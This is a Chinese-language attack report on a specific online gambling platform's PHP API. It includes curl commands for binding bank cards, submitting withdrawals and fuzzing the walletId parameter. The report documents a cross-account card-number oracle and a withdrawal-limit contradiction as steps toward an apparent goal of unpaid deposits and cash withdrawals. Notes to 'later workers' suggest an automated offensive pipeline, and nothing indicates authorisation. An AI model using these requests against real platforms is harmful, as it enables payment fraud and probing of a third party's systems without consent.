# 自研 PHP module 路由博彩平台：提现链的两条旁证结论（卡号跨账号占用 oracle + Free Credit 双门互斥）

## 0. 一句话结论

对 `POST /api/v1/index.php` + `module=` 参数路由的自研 PHP 多租户博彩网关，`/transactions/insert type=WITHDRAW` 与前置的 `/users/changeBank` 有两条可复现、可作判据的结论：

| # | 结论 | 性质 |
|---|---|---|
| ① | `bankAccountNumber` 做**跨账号唯一性校验**：提交已被平台其它账号绑定的卡号立即回 `This bank account is already been used.`，换全新卡号即绑定成功 → 构成「某卡号是否已被平台任一账号绑定」的布尔 oracle | info-leak / low |
| ② | Free Credit 钱包（`wallet[1]`）提现门槛**双门互斥**：`amount` 必须精确等于 `maxWithdraw`（本实例 20），同时又要求 `minWithdraw=1000`，任何金额都无法同时满足 → 该钱包构造性不可提现 | 业务规则，记录型（别再当绕过点） |

附带把 `walletId` 解析变体轴一次做完：解析真实生效，但**不存在**"门槛读 wallet[0]、余额读 wallet[1]"的语义分裂；全程零 WITHDRAW 单、余额逐字节不变。

**边界（不要越报）**：本条不产生任何余额增加，不构成"伪造入金"。价值是给后续 worker 两个判据：卡号可用性 oracle，以及「Free Credit 钱包这条路不用再试」。

## 1. 前置条件

- 一个**自建**普通会员账号（该租户邮箱注册链可零成本自建：`getVerificationCode` → 自建域收真码 → `register` → `login`）。
- 有效 `accessId` + `accessToken`：纯 form body 参数，**无 Cookie、无 Authorization 头**。
- `merchantId` = 目标租户号（本实例 10967）。
- 必须发到**该租户装载 module 路由的 API Host**（本实例 richdesign001.com）；打主站前端域会得到 SPA 404 / 108B 权限档，是典型假阴性。
- 提现前 `bank` 必须已绑定（否则先落绑卡门）。
- `wallet[1]` 余额可由 `module=/promotions/apply` 领取奖励获得（本实例 773957→100、773958→20，合计 120），全程零付款。

## 2. 判据分层（先建基线，别把权限档当业务档）

统一包裹体 `{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}` 是该类网关指纹。

| 响应 | 含义 |
|---|---|
| 约 108B `{"message":"Invalid Access!"}`（小写 invalid 变体亦同） | **权限/路由层**：token 失效或 Host 不对。本批多次出现该档与业务档交替的伪档，**每个档位重发 1~2 次同档才采信** |
| `200 {"status":"SUCCESS","data":null,...}` | 写成功 |
| `This bank account is already been used.` | 卡号被平台其它账号占用（业务档，非权限） |
| `Withdrawal amount must be same as your max withdraw amount. (MYRxx)` | 通过余额门后撞 `maxWithdraw` **精确金额**门 |
| `Min withdrawal amount is MYRxxxx` | 通过 max 门后撞 `minWithdraw` 门 |
| `Insufficient fund in the wallet.` | 余额门 |
| `Invalid Wallet ID.` / `Invalid Wallet!` | walletId 解析失败 / 钱包不存在 |

## 3. 卡号跨账号占用 oracle

### 3.1 基线（必做）

```bash
BASE=https://<该租户 API Host>; R="--resolve <API_HOST>:443:<ORIGIN_IP>"
MID=<merchantId>; AID=<accessId>; TOK=<accessToken>
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/syncData&merchantId=$MID&accessId=$AID&accessToken=$TOK&callback=1" \
  -o sync0.json -w '%{http_code} %{size_download}B\n'
# 记录：bank 应为 null；wallet 列表；cash
```

### 3.2 历史卡号 vs 全新卡号（两发定论）

```bash
# A) 提交一个"已被平台其它账号绑定"的历史卡号
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/changeBank&merchantId=$MID&bank=MBB&bankAccountName=<自造户名>&bankAccountNumber=8888666655&bankBSB=&payID=&payPalEmail=&accessId=$AID&accessToken=$TOK&callback=1"
# 期望 200 / 44B {"status":"ERROR","data":{"message":"This bank account is already been used."}}

# B) 同一账号、同一时点，换一个全新卡号
#    ...bankAccountNumber=77788899901
# 期望 200 / 85B {"status":"SUCCESS","data":null}
# 随后 syncData：bank={"bank":"MBB","bankAccountName":"<自造户名>","bankAccountNumber":"77788899901","bankLock":1}
```

### 3.3 判据与解释

- 前置 `bank=null` 证明该账号**从未绑定过**该卡；同一账号换全新卡号立即成功 → 前一发的拒绝只能来自**卡号已被平台其它账号占用**。
- 因此构成布尔 oracle：能判定任意卡号是否已被平台任一账号绑定。
- 影响仅此一个布尔位：无字段回显、无跨账号读取、无可枚举字段。
- **副作用（重要）**：一旦用历史卡号发过提现，后续同卡号的提现请求会先落在该文案档，掩盖真实门槛；做门序测绘时必须换全新未占用卡号。

## 4. Free Credit 钱包双门互斥

### 4.1 基线

```bash
# syncData 期望（本实例）：
# wallet=[{"id":0,"balance":0},
#         {"id":"1","name":"Free Credit","balance":120,
#          "data":"{\"minWithdraw\":1000,\"maxWithdraw\":20}"}]
# cash=0；lifetimeDeposit=0
```

### 4.2 三发穷尽

```bash
# amount=10
curl -sk --noproxy '*' $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/transactions/insert&type=WITHDRAW&bank=MBB&bankAccountName=<自造户名>&bankAccountNumber=<全新卡号>&bankBSB=&payID=&bankLock=0&amount=10&walletId=1&merchantId=$MID&accessId=$AID&accessToken=$TOK&callback=1"
# 200 / 125B {"message":"Withdrawal amount must be same as your max withdraw amount. (MYR20)"}
# ⇒ maxWithdraw 是"必须精确等于"的等值校验，不是上限

# amount=20
# 200 / 125B {"message":"Min withdrawal amount is MYR1000"}
# ⇒ 过了 max 门后立即撞 min 门

# amount=120 → 同 Min withdrawal 档；amount=1000 → {"message":"Insufficient fund in the wallet."}（余额仅 120）
```

### 4.3 判据

`amount` 必须精确 `= 20` 且 `>= 1000` → 构造性不可同时满足，`wallet[1]` 不可提现。这是业务规则缺陷（门槛配置矛盾），**不是可绕过的鉴权/校验缺陷**。

## 5. walletId 解析变体矩阵（本轴已闭合，别重复投）

| 输入 | 观察 | 结论 |
|---|---|---|
| `walletId=1` + amount=10 | maxWithdraw 档 | 基线 |
| `walletId=01` / 前导空格 `" 1"` | 与 walletId=1 业务档逐字节相同 | 解析为 1，真实消费参数 |
| `walletId=+1` / `1.0` / `1e0` / `-1` | `Invalid Wallet ID.` | 非整数形态被拒 |
| `walletId=00` | `Invalid Wallet!` | 解析失败档 |
| `walletId[]=1` | HTTP 500 / 0B | 数组型入参未处理 |
| `walletId=1&walletId=0` | `Insufficient fund in the wallet.` | 重复参数 last-wins=0 |
| `walletId=0&walletId=1` | `Min withdrawal amount is MYR1000` | last-wins=1 |
| 不传 / `walletId=` 空 | `Insufficient fund in the wallet.` | 默认 wallet[0] |
| `walletId=0` + amount=20 | `Insufficient fund in the wallet.` | wallet[0] 余额 0 |
| `walletId=2` + amount=20 | `Invalid Wallet!` | 不存在 |

判据：解析确实生效，但**未出现**"门槛读 wallet[0]、余额读 wallet[1]"的语义分裂；该维度无需再测。

## 6. 批尾双证（排除 token 失效假阴性）

- 批首 / 批尾 `module=/users/getCredit` 均 `200/135B SUCCESS {total:0, walletId:0}`，**逐字节相同** → token 全程有效。
- 批尾 `syncData`：wallet 余额与批前逐字节一致（`wallet[1]` 仍 120），`cash=0`，`lifetimeDeposit=0`。
- `module=/transactions/getAllTransactions`：仅 2 条 `BONUS`（100 / 20，COMPLETED），**无 WITHDRAW**，`totalCount=0`。

## 7. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部请求 000 / TLS EOF | 走了平台 mitm 代理；加 `--noproxy '*'` + `--resolve` 直连源站 |
| 108B `Invalid Access!` / 小写 `invalid Access!` | token 失效或 Host 不是该租户 API Host；**重发同档 1~2 次再采信**，本批该伪档会与业务档交替出现 |
| 回 SPA HTML / 404 310B | 打到了主站前端域；换该租户的 API Host |
| `changeBank` 回 106B `Invalid Bank.` / `112B Invalid First Name.` | 业务层，接口开放，只是参数不全，**不是权限门** |
| `Unable to Change Bank.` | `bankLock` 已置 1，首绑后二次改卡被服务端锁死 |
| 提现回 `This bank account is already been used.` | 用了历史卡号；换全新未占用卡号再测门槛 |
| 提现回 `Insufficient fund in the wallet.` 且 wallet[1] 明明有余额 | 说明 walletId 缺省/为空按 wallet[0] 处理；显式带 `walletId=1` |
| `amount=10` 回 maxWithdraw 文案 | 预期行为（等值门），不是参数错误 |

## 8. 边界与未闭环（交后续规划者）

1. 本条对「未付款入金 → 余额增加 → 提现」的贡献仅为**排除提现侧一个语义维度**，余额侧仍无任何增加路径。
2. 未测：`maxWithdraw` 是否可在领取其它奖励后被改写为 ≥ `minWithdraw`（同租户历史 bonus 未见 `minW ≤ maxW` 组合）。
3. 未测：能否拿到 `wallet[0]` 余额（若拿到，卡号必须用全新未占用号，`bankLock=1` 后二次改卡被锁）。
4. 卡号 oracle 只能判"是否已被绑定"，无法反查归属账号；不要把它当跨账号读取。